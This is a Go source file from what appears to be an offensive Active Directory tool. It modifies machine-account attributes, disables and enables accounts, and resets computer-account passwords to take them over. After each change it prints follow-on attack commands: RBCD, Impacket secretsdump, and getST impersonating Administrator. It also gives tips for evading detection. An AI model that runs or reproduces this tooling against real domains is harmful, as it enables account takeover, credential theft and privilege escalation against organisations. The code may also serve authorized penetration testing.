package ldap

import (
	"fmt"
	"strings"

	"github.com/go-ldap/ldap/v3"
	"github.com/stingrai-io/stingad/internal/auth"
	"github.com/stingrai-io/stingad/internal/output"
)

// SetMachineAttribute modifies a machine account attribute
func SetMachineAttribute(machineName, attribute, value string, append bool) error {
	output.PrintHeader("Set Machine Account Attribute")
	output.PrintInfo("Machine: %s", machineName)
	output.PrintInfo("Attribute: %s", attribute)
	output.PrintInfo("Value: %s", value)
	output.PrintInfo("Mode: %s", map[bool]string{true: "Append", false: "Replace"}[append])

	ctx := auth.GetContext()
	if ctx == nil {
		return fmt.Errorf("not connected to domain")
	}

	// Ensure LDAP connection
	if ctx.Conn == nil {
		if err := ctx.Connect(); err != nil {
			return fmt.Errorf("failed to connect to LDAP: %w", err)
		}
	}

	// Normalize machine name
	machineSearch := strings.TrimSuffix(machineName, "$")

	// Find machine account
	filter := fmt.Sprintf("(&(objectClass=computer)(samAccountName=%s$))", machineSearch)
	attributes := []string{"distinguishedName", "samAccountName"}

	result, err := ctx.Search(filter, attributes, ctx.BaseDN)
	if err != nil || len(result.Entries) == 0 {
		return fmt.Errorf("machine account not found: %s", machineName)
	}

	machineDN := result.Entries[0].DN
	output.PrintVerbose("DN: %s", machineDN)

	// Validate attribute is writable
	if !isWritableAttribute(attribute) {
		output.PrintWarning("Warning: %s may not be writable by unprivileged users", attribute)
	}

	// Create modify request
	modReq := ldap.NewModifyRequest(machineDN, nil)

	if append {
		// Append value
		modReq.Add(attribute, []string{value})
	} else {
		// Replace value
		modReq.Replace(attribute, []string{value})
	}

	// Execute modification
	if err := ctx.Conn.Modify(modReq); err != nil {
		return fmt.Errorf("failed to modify attribute: %w", err)
	}

	output.PrintSuccess("✓ Attribute modified successfully!")
	output.PrintInfo("Machine: %s", machineName)
	output.PrintInfo("Attribute: %s = %s", attribute, value)

	// Show attack opportunities based on attribute
	showAttributeAttackInfo(attribute, value)

	return nil
}

// DisableMachine disables a machine account
func DisableMachine(machineName string) error {
	output.PrintHeader("Disable Machine Account")
	output.PrintInfo("Machine: %s", machineName)

	ctx := auth.GetContext()
	if ctx == nil {
		return fmt.Errorf("not connected to domain")
	}

	// Ensure LDAP connection
	if ctx.Conn == nil {
		if err := ctx.Connect(); err != nil {
			return fmt.Errorf("failed to connect to LDAP: %w", err)
		}
	}

	// Normalize machine name
	machineSearch := strings.TrimSuffix(machineName, "$")

	// Find machine account
	filter := fmt.Sprintf("(&(objectClass=computer)(samAccountName=%s$))", machineSearch)
	attributes := []string{"distinguishedName", "userAccountControl"}

	result, err := ctx.Search(filter, attributes, ctx.BaseDN)
	if err != nil || len(result.Entries) == 0 {
		return fmt.Errorf("machine account not found: %s", machineName)
	}

	entry := result.Entries[0]
	machineDN := entry.DN

	// Get current UAC
	uacStr := entry.GetAttributeValue("userAccountControl")
	var uac int
	fmt.Sscanf(uacStr, "%d", &uac)

	// Check if already disabled
	const ACCOUNTDISABLE = 0x0002
	if uac&ACCOUNTDISABLE != 0 {
		output.PrintWarning("Machine account is already disabled")
		return nil
	}

	// Set ACCOUNTDISABLE flag
	newUAC := uac | ACCOUNTDISABLE

	// Modify UAC
	modReq := ldap.NewModifyRequest(machineDN, nil)
	modReq.Replace("userAccountControl", []string{fmt.Sprintf("%d", newUAC)})

	if err := ctx.Conn.Modify(modReq); err != nil {
		return fmt.Errorf("failed to disable machine: %w", err)
	}

	output.PrintSuccess("✓ Machine account disabled!")
	output.PrintInfo("Machine: %s", machineName)

	return nil
}

// EnableMachine enables a machine account
func EnableMachine(machineName string) error {
	output.PrintHeader("Enable Machine Account")
	output.PrintInfo("Machine: %s", machineName)

	ctx := auth.GetContext()
	if ctx == nil {
		return fmt.Errorf("not connected to domain")
	}

	// Ensure LDAP connection
	if ctx.Conn == nil {
		if err := ctx.Connect(); err != nil {
			return fmt.Errorf("failed to connect to LDAP: %w", err)
		}
	}

	// Normalize machine name
	machineSearch := strings.TrimSuffix(machineName, "$")

	// Find machine account
	filter := fmt.Sprintf("(&(objectClass=computer)(samAccountName=%s$))", machineSearch)
	attributes := []string{"distinguishedName", "userAccountControl"}

	result, err := ctx.Search(filter, attributes, ctx.BaseDN)
	if err != nil || len(result.Entries) == 0 {
		return fmt.Errorf("machine account not found: %s", machineName)
	}

	entry := result.Entries[0]
	machineDN := entry.DN

	// Get current UAC
	uacStr := entry.GetAttributeValue("userAccountControl")
	var uac int
	fmt.Sscanf(uacStr, "%d", &uac)

	// Check if already enabled
	const ACCOUNTDISABLE = 0x0002
	if uac&ACCOUNTDISABLE == 0 {
		output.PrintWarning("Machine account is already enabled")
		return nil
	}

	// Clear ACCOUNTDISABLE flag
	newUAC := uac &^ ACCOUNTDISABLE

	// Modify UAC
	modReq := ldap.NewModifyRequest(machineDN, nil)
	modReq.Replace("userAccountControl", []string{fmt.Sprintf("%d", newUAC)})

	if err := ctx.Conn.Modify(modReq); err != nil {
		return fmt.Errorf("failed to enable machine: %w", err)
	}

	output.PrintSuccess("✓ Machine account enabled!")
	output.PrintInfo("Machine: %s", machineName)

	return nil
}

// TakeoverComputer resets a computer account password (requires GenericAll)
func TakeoverComputer(computerName, newPassword string) error {
	output.PrintHeader("Computer Account Takeover")
	output.PrintInfo("Target: %s", computerName)

	ctx := auth.GetContext()
	if ctx == nil {
		return fmt.Errorf("not connected to domain")
	}

	// Ensure LDAP connection
	if ctx.Conn == nil {
		if err := ctx.Connect(); err != nil {
			return fmt.Errorf("failed to connect to LDAP: %w", err)
		}
	}

	// Normalize computer name
	computerSearch := strings.TrimSuffix(computerName, "$")

	// Find computer account
	filter := fmt.Sprintf("(&(objectClass=computer)(samAccountName=%s$))", computerSearch)
	attributes := []string{"distinguishedName", "samAccountName", "dNSHostName"}

	result, err := ctx.Search(filter, attributes, ctx.BaseDN)
	if err != nil || len(result.Entries) == 0 {
		return fmt.Errorf("computer account not found: %s", computerName)
	}

	entry := result.Entries[0]
	computerDN := entry.DN
	// AD normalises sAMAccountName to its schema case on return, so a
	// case-sensitive "samAccountName" lookup comes back empty — use EqualFold.
	samName := entry.GetEqualFoldAttributeValue("sAMAccountName")
	dnsName := entry.GetAttributeValue("dNSHostName")

	output.PrintVerbose("DN: %s", computerDN)
	output.PrintVerbose("DNS Name: %s", dnsName)

	// Generate password if not provided
	if newPassword == "" {
		newPassword = generateRandomPassword(16)
		output.PrintInfo("Generated password: %s", newPassword)
	}

	// Encode password
	passwordBytes := encodePassword(newPassword)

	// Reset password
	modReq := ldap.NewModifyRequest(computerDN, nil)
	modReq.Replace("unicodePwd", []string{string(passwordBytes)})

	if err := ctx.Conn.Modify(modReq); err != nil {
		return fmt.Errorf("failed to reset password: %w", err)
	}

	output.PrintSuccess("✓ Computer account password reset!")
	output.Print("")
	output.PrintInfo("Computer: %s", samName)
	output.PrintInfo("Password: %s", newPassword)
	output.Print("")

	// Show attack opportunities
	output.PrintWarning("Attack Opportunities:")
	output.Print("")

	output.PrintInfo("1. Use computer account for RBCD attack:")
	output.Print("  stingad auto-rbcd --target DC01$ --controlled %s", samName)
	output.Print("")

	output.PrintInfo("2. Authenticate as computer (Impacket):")
	output.Print("  getTGT.py %s/%s:'%s'", ctx.Domain, samName, newPassword)
	output.Print("  secretsdump.py -k -no-pass %s/%s@%s", ctx.Domain, samName, dnsName)
	output.Print("")

	output.PrintInfo("3. Request service tickets:")
	output.Print("  getST.py -spn cifs/%s -impersonate Administrator \\", dnsName)
	output.Print("    %s/%s:'%s'", ctx.Domain, samName, newPassword)
	output.Print("")

	output.PrintWarning("Note: Computer will lose domain trust after password reset!")
	output.PrintInfo("The computer will need to rejoin the domain to function normally.")

	return nil
}

// Helper functions

// isWritableAttribute checks if an attribute is typically writable by account creator
func isWritableAttribute(attr string) bool {
	writableAttrs := []string{
		"description",
		"displayName",
		"dNSHostName",
		"servicePrincipalName",
		"userAccountControl",
		"msDS-AdditionalDnsHostName",
		"msDS-AllowedToActOnBehalfOfOtherIdentity",
		"sAMAccountName",
		"userParameters",
	}

	attrLower := strings.ToLower(attr)
	for _, writable := range writableAttrs {
		if strings.ToLower(writable) == attrLower {
			return true
		}
	}

	return false
}

// showAttributeAttackInfo shows attack opportunities based on modified attribute
func showAttributeAttackInfo(attribute, value string) {
	output.Print("")
	output.PrintWarning("Attack Opportunities:")

	attrLower := strings.ToLower(attribute)

	switch attrLower {
	case "serviceprincipalname":
		output.PrintInfo("  • Modified SPN - can now Kerberoast this account")
		output.PrintInfo("  • Command: stingad kerberoast")

	case "msds-allowedtoactonbehalfofotheridentity":
		output.PrintInfo("  • RBCD configured - can impersonate users to this computer")
		output.PrintInfo("  • Use: stingad auto-rbcd to complete the attack")

	case "dnshostname":
		output.PrintInfo("  • DNS hostname changed - may affect service resolution")
		output.PrintInfo("  • Can be used for service hijacking")

	case "description":
		output.PrintInfo("  • Description modified - useful for notes/tracking")
		output.PrintInfo("  • Avoid obvious attack indicators")

	case "samaccountname":
		output.PrintInfo("  • Account name changed (removed $ suffix makes it look like user)")
		output.PrintInfo("  • Can be used to evade detection")
		output.PrintInfo("  • Note: May cause issues with Kerberos authentication")

	case "useraccountcontrol":
		output.PrintInfo("  • UAC flags modified - may affect account behavior")
		output.PrintInfo("  • Common flags: 512=enabled, 514=disabled, 66048=no password")

	default:
		output.PrintInfo("  • Attribute '%s' modified successfully", attribute)
	}
}
